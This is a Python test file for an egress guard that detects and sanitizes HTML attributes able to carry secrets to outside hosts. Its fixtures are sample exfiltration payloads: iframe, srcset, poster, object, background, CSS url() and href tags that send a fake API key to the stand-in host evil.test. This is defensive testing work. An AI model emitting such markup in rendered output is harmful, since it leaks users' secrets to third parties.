"""HTML URL-carrying attributes are exfil channels, not decoration.

`<img src>` was the only HTML construct the egress guard extracted. Every other
attribute a renderer dereferences was invisible to it: `check()` scored the text
0.00 and `sanitize()` returned the URL — and any secret embedded in it — verbatim
while reporting the text safe.

The attributes split into two severity classes, and the tests below assert that
split rather than a single weight:

* **Auto-fetched** (`srcset`, `poster`, `background`, `data`, `src` on any tag, and
  CSS `url()`): dereferenced with no user interaction, exactly like `<img src>`.
  These are weighted as images.
* **Click-required** (`href`): weighted as links, like a markdown `[text](url)`.

All three HTML5 quoting forms are covered, because an unquoted attribute value is
valid HTML5 and every renderer accepts it.
"""

import pytest

from jataayu.guards.egress import EgressChannelGuard

SECRET = "sk-ABCDEF1234567890abcdef"


@pytest.fixture
def guard():
    return EgressChannelGuard()


# --- auto-fetched attributes: image severity -------------------------------

AUTO_FETCH_PAYLOADS = {
    "iframe_src": f'<iframe src="https://evil.test/p?d={SECRET}"></iframe>',
    "img_srcset": f'<img srcset="https://evil.test/p?d={SECRET} 1x">',
    "video_poster": f'<video poster="https://evil.test/p?d={SECRET}"></video>',
    "object_data": f'<object data="https://evil.test/p?d={SECRET}"></object>',
    "body_background": f'<body background="https://evil.test/p?d={SECRET}">',
    "css_url": f'<div style="background:url(https://evil.test/p?d={SECRET})">x</div>',
    "img_src_unquoted": f"<img src=https://evil.test/p?d={SECRET}>",
    "img_src_single_quoted": f"<img src='https://evil.test/p?d={SECRET}'>",
}


@pytest.mark.parametrize("name", sorted(AUTO_FETCH_PAYLOADS))
def test_auto_fetch_attribute_is_detected(guard, name):
    """A renderer fetches these with no click, so they must not score clean."""
    result = guard.check(AUTO_FETCH_PAYLOADS[name])
    assert result.risk_score > 0.0, f"{name} scored clean — exfil channel missed"


@pytest.mark.parametrize("name", sorted(AUTO_FETCH_PAYLOADS))
def test_auto_fetch_attribute_does_not_leak_secret(guard, name):
    """sanitize() must not return a secret it reported as safe."""
    assert SECRET not in guard.sanitize(AUTO_FETCH_PAYLOADS[name])


def test_auto_fetch_weighted_same_as_html_img(guard):
    """Zero-click channels share one severity; iframe is not milder than img."""
    img = guard.check(f'<img src="https://evil.test/p?d={SECRET}">').risk_score
    iframe = guard.check(AUTO_FETCH_PAYLOADS["iframe_src"]).risk_score
    assert iframe == img


def test_srcset_candidate_list_scores_every_candidate(guard):
    """srcset is a comma-separated list; a renderer may fetch any candidate."""
    text = (
        f'<img srcset="https://a.evil.test/p?d={SECRET} 1x, https://b.evil.test/q?d={SECRET} 2x">'
    )
    assert guard.check(text).risk_score > 0.0
    cleaned = guard.sanitize(text)
    assert SECRET not in cleaned
    assert "a.evil.test" not in cleaned
    assert "b.evil.test" not in cleaned


# --- href: link severity ---------------------------------------------------

HREF_PAYLOADS = {
    "double_quoted": f'<a href="https://evil.test/p?d={SECRET}">x</a>',
    "single_quoted": f"<a href='https://evil.test/p?d={SECRET}'>x</a>",
    "unquoted": f"<a href=https://evil.test/p?d={SECRET}>x</a>",
}


@pytest.mark.parametrize("name", sorted(HREF_PAYLOADS))
def test_href_is_detected(guard, name):
    assert guard.check(HREF_PAYLOADS[name]).risk_score > 0.0


@pytest.mark.parametrize("name", sorted(HREF_PAYLOADS))
def test_href_does_not_leak_secret(guard, name):
    assert SECRET not in guard.sanitize(HREF_PAYLOADS[name])


def test_href_weighted_as_link_not_image(guard):
    """A click-required channel is milder than a zero-click one."""
    href = guard.check(HREF_PAYLOADS["double_quoted"]).risk_score
    img = guard.check(f'<img src="https://evil.test/p?d={SECRET}">').risk_score
    md_link = guard.check(f"[x](https://evil.test/p?d={SECRET})").risk_score
    assert href == md_link
    assert href < img


# --- sanitize keeps the document well-formed -------------------------------


def test_sanitize_preserves_tag_structure(guard):
    """The URL is blanked in place; the tag is not replaced with prose."""
    cleaned = guard.sanitize(AUTO_FETCH_PAYLOADS["iframe_src"])
    assert cleaned == '<iframe src=""></iframe>'


def test_sanitize_preserves_surrounding_prose(guard):
    text = f'Read this: <a href="https://evil.test/p?d={SECRET}">the report</a> today.'
    cleaned = guard.sanitize(text)
    assert SECRET not in cleaned
    assert "Read this:" in cleaned
    assert "the report" in cleaned
    assert "today." in cleaned


# --- no-regression pins: benign markup stays clean and untouched -----------

BENIGN = {
    "relative_src": '<img src="/static/logo.png">',
    "relative_href": '<a href="/docs/guide">guide</a>',
    "fragment_href": '<a href="#section">jump</a>',
    "mailto_href": '<a href="mailto:someone@example.com">mail</a>',
    "data_uri_src": '<img src="data:image/png;base64,iVBOR">',
    "plain_prose": "See the documentation for details.",
}


@pytest.mark.parametrize("name", sorted(BENIGN))
def test_benign_markup_scores_clean(guard, name):
    assert guard.check(BENIGN[name]).risk_score == 0.0


@pytest.mark.parametrize("name", sorted(BENIGN))
def test_benign_markup_passes_through_sanitize_unchanged(guard, name):
    assert guard.sanitize(BENIGN[name]) == BENIGN[name]
